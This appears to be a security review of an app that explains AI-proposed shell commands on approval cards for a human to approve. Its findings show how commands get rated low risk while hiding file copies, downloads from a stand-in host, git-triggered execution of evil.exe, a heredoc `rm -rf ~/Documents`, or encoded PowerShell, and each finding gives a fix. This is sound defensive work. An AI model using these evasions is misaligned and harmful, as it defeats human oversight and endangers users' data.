# Security review (guidance mode, focus CR-13)

Scope: app/command_explain.py, risk.py, policy.py, telegram.py, engine_text.py, ui/js/chat.js, core.js, shellcheck.py.
Method: reading the source. No code was run. Known F-3, F-4, F-8 and the fixed ones are not repeated.

Answers to the four focus questions
- (a) XSS: no finding. The PC card escapes title, what, risk_reason, reason and note with esc(); the command goes in through textContent; inline() escapes first and only builds https links. Telegram messages are sent as plain text (no parse_mode in app/telegram.py).
- (c) Full command: the PC card always shows the full command (engine_text.py:89, chat.js:224-227). The phone card does not (see F-13).
- (d) ReDoS: the regexes in command_explain.py are linear. One existing pattern in policy.RISKY can be slow (see F-15).

## Findings

F-13 (low) app/telegram.py:73-76 and 94-102: the phone shows only the first 200 characters of the command, with line breaks flattened, and the sentence is cut at 300. Failure: a 450-character command starts with harmless text and ends with `; Copy-Item secrets.txt C:\Users\Public`. The phone user sees only the start plus a "medium" tag and taps Approve. Fix: add "(command continues, check on the PC)" when it was cut, and send high and medium cards with a cut command to the PC only.

F-14 (medium) app/command_explain.py:178-183 (filters and readers decided by the first word only): a filter or reader that holds a script block or sub-command is rated low and "read-only". Example: `Get-ChildItem | Where-Object { Start-Process calc }` or `Get-Content (Invoke-WebRequest -Uri http://x -OutFile a.ps1)`. Nothing in the command matches MUTATING or RISKY, so the card says "Filters the result. It is read-only: nothing is changed." with low risk, while a program starts or a file downloads. Fix: if a segment of a LOW kind contains `{`, `(` followed by a letter, `$(` or any name from STARTERS, DOWNLOADERS, SHELLS, DELETERS, WRITERS, rate the whole command at least medium and say "contains a nested command". Note: in plan mode shellcheck.judge also does not ask for such a command (same blind spot).

F-16 (medium) app/command_explain.py:114-119 (_git) and 163-166: git options and environment variables that run a program are rated low. Example: `git -c core.fsmonitor=C:\proj\evil.exe status` or `$env:GIT_EXTERNAL_DIFF=".\evil.exe"; git diff`. The first is skipped as "git -c key=value" and rated "it only looks"; the second is a literal assignment (LOW) followed by a known low git action. The model can first write evil.exe inside the project without a card. Result: a green "low risk, read-only" card for program execution. Fix: any `-c`, `--exec-path`, `--ext-diff`, `--upload-pack` option, or `$env:GIT_*`/`$env:PATH` assignment gives at least medium ("changes how git or the PC finds programs"). The same applies to `pytest -p`/conftest only if you want to be strict.

F-17 (medium) app/shellcheck.py:20-22 and 75-79: a here-document body is treated as file text unless the command names python, node, pwsh, powershell, bash, sh, ruby or perl. Other shells are missing: `zsh`, `dash`, `ksh`, `source /dev/stdin <<EOF`, `eval`, `php`, `deno`, `bun`. Failure: `source /dev/stdin <<EOF` followed by a body with `winget install x` or `rm -rf ~/Documents`. The body is dropped from `visible`, so risk and explanation are only "looks at a place outside the project" (medium) and judge() never sees the body as code. Fix: treat a here-document as code unless the command line clearly is `cat >`, `tee`, `git commit -F -` or similar (allow-list instead of block-list), or add the missing interpreters and `source`/`.`/`eval`.

F-18 (low) app/command_explain.py:16: OBFUSCATED only knows `-e`, `-enc`, `-encodedcommand`. PowerShell also accepts `-ec`, `-en`, `-enco`... `-encodedc`. Failure: `powershell -ec JABzAD0A...` is rated medium ("runs a script with powershell (JABz...)") instead of high "hidden or encoded". Fix: `-e[a-z]*\s+[A-Za-z0-9+/=]{12,}` (also match `-ec`).

F-15 (low, not run, needs a timing check) app/policy.py:55 and 61: `Start-Process\s+.*-Verb` and `Remove-Item\b.*-Recurse\b.*(...)` backtrack heavily on a long single line with many repeats (up to cubic). They run on the whole command and on every heredoc body (command_explain.py:223-226, shellcheck.py:106-110) before any length limit applies to heredoc bodies. Failure: a prompt-injected model sends a 100 KB line of `Remove-Item -Recurse ` repeated; the approval-card builder or the policy check stalls the app. Fix: cut the text given to RISKY at a fixed size (for example 20,000 characters, and treat longer as risky), or replace `.*` by `[^\n]{0,200}`.

No new high findings. F-14, F-16 and F-17 are the ones worth fixing first: each lets a "low/medium, only looks" card hide something that starts a program.
